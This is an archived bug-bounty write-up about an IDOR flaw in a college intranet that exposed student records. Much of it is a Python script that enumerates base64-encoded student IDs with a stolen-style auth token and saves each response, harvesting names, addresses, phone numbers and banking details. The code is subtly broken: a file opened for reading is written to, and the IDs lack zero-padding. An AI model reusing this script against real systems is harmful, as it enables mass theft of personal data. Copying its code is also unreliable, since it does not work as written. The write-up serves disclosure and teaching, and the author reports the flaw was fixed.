# Hacking my college intranet (Bug Bounty)

- **Source URL:** https://medium.com/@boogsta/hacking-my-college-intranet-8f77f5d8fe60?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240221051014/https://medium.com/@boogsta/hacking-my-college-intranet-8f77f5d8fe60
- **Fetched:** 2026-12-17
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/4959 (id 4959)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
This bug took place on the intranet of the college I was studying at back in 2019 so this required a user/attacker to have access to the intranet already with some sort of valid credentials. First thing to do in any bug hunt is to see what is being sent through the network. to my surprise I seen a request that was something like

*https://redacted.com/student/studentID/students?getStudentDetails.svc*

Upon opening the URL in a new tab I was greeted with base64 strings and also some variables such as

*Firstname, Lastname, Email*

I copied some of the base64 and decoded it and it was my information encoded. Nice. In the URL you might have noticed there was ***studentID*** this wasn’t exactly like this however, it was more base64 and decoding it revealed it was my student ID. Now posed the question, what happens if I change the student ID to someone else?

Our student ID’s followed a format when they was being created. For example they was 8 digits long, but they all had a set prefix. The prefix was,

*1301, 1302, 1303,1304, 1305 etc*

Your prefix was determined by which college you studied at as there was 5 colleges linked to 1 intranet. This will come in hand later.

As mentioned before, we now want to test if we can set the student ID to someone else’s and return their data instead. I knew our student email also started with our ID too so I went onto Outlook and decided to search for my friends ID and then encoded it into base64 and then inserted it into the URL and sure enough we got my friends information. So we have identified a IDOR (Insecure Direct Object Reference) vulnerability within the web app now how can this be escalated?

As we mentioned before each student ID had a prefix then was followed by 4 more digits. This means we have a nice starting area and somewhere to start grabbing the information.

I’ll talk through how we are going to do this now with python and the exact way I did it. Keep in mind, this was something from when I was just starting out as a programmer so be nice. If I was to do this now the script would be more efficient.

I’ll also only be going over how I did it with just the 1301 prefix. The rest is exactly the same.

First we need to import the base64 and requests library into a python file as these are the two we need to perform and create this exploit. We need to set two variables, first variable is our default ID and second is the number we keep going up

```
start_num = int(1301)
n = 0
```
Now we need to make a for loop that will keep running our code and adding one to the starting number. We also need to convert the variables into strings as right now they are integers. After we have done this we then want to encode them into base64 and then print them to the screen so we know it is all working. First section of our code will look like this

```
import base64, requests
start_num = int(1301)
n = 0
for i in range(10):
    start_num = str(start_num)
    n = str(n)
    final_string = start_num + n
    final_string_bytes = final_string.encode("ascii")
    base64_bytes = base64.b64encode(final_string_bytes)
    base64_string = base64_bytes.decode("ascii")
    print(final_string, '->', base64_string)
    start_num = int(start_num)
    n = int(n)
    n = n + 1
```
As you can see we are taking our first variable, adding the second variable to it, encoding it and then adding one each time and this is now giving us the base64 encoded value of the numerical string. Now we need to make the requests to the intranet. We can do this with the python requests module. However, we also need to remember we have to add our authorization headers to the script too. To do this we are now going to add a variable with the name `headers` and also the header of `Authorization` followed by a random string, however, when I originally exploited this it was a login token a bit like Discord. It’ll look something like this

`headers = {"Authorization": "kfskhfksjdhfksdhfksdhkjfsdjkfhsdkjfhskdhfkshfsjd"}`
We now need to set our URL into a variable as well as creating our request so instead of print we need to make a request to the URL to get our data. This can be done by doing the following in python

```
url = f'https://redacted.com/student/{base64_string}/students?getStudentDetails.svc'
res = requests.get(url, headers=headers)
```
The exploit now looked like this

```
import base64, requests
start_num = int(1301)
n = 0
for i in range(10):
    headers = {"Authorization": "kfskhfksjdhfksdhfksdhkjfsdjkfhsdkjfhskdhfkshfsjd"}
    start_num = str(start_num)
    n = str(n)
    final_string = start_num + n
    final_string_bytes = final_string.encode("ascii")
    base64_bytes = base64.b64encode(final_string_bytes)
    base64_string = base64_bytes.decode("ascii")
    url = f'https://redacted.com/student/{base64_string}/students?getStudentDetails.svc'
    res = requests.get(url, headers=headers)
    if res.status_code == 200:
        print(url, '-> DONE')
    else:
        print(url, '-> ERROR')
    
    #print(final_string, '->', base64_string)
    start_num = int(start_num)
    n = int(n)
    n = n + 1
```
I also added a if statement to make sure the response is 200 and if so we get a success statement if not we get a error statement.

Finally we need to write the data into a file, to do this we are going to do the following

```
with open(f'{last_string}.txt', 'r') as f:
  f.write(res)
  f.close()
```
This will save all the data we got from the get request into a text file. The final thing to do is to replace all of the `=` with nothing this can be done by simply using

`last_string = base64_string.replace('=', '')`
The final exploit is displayed below

```
import base64, requests
start_num = int(1301)
n = 0
for i in range(9999):
    headers = {"Authorization": "kfskhfksjdhfksdhfksdhkjfsdjkfhsdkjfhskdhfkshfsjd"}
    start_num = str(start_num)
    n = str(n)
    final_string = start_num + n
    final_string_bytes = final_string.encode("ascii")
    base64_bytes = base64.b64encode(final_string_bytes)
    base64_string = base64_bytes.decode("ascii")
    last_string = base64_string.replace('=', '')
    url = f'https://redacted.com/student/{last_string}/students?getStudentDetails.svc'
    res = requests.get(url, headers=headers)
    if res.status_code == 200:
        with open(f'{last_string}.txt', 'r') as f:
            f.write(res)
            f.close()
        print(url, '-> DONE')
    else:
        print(url, '-> ERROR')
    
    #print(final_string, '->', base64_string)
    start_num = int(start_num)
    n = int(n)
    n = n + 1
```
Then the exploit would have looped through all of the student IDs and gathered all of the data. This included

1. Names
2. Phone Numbers
3. Home Addresses
4. Banking Information (If the student had a bursary)

This was reported to the head of IT at the time and was fixed within a week.
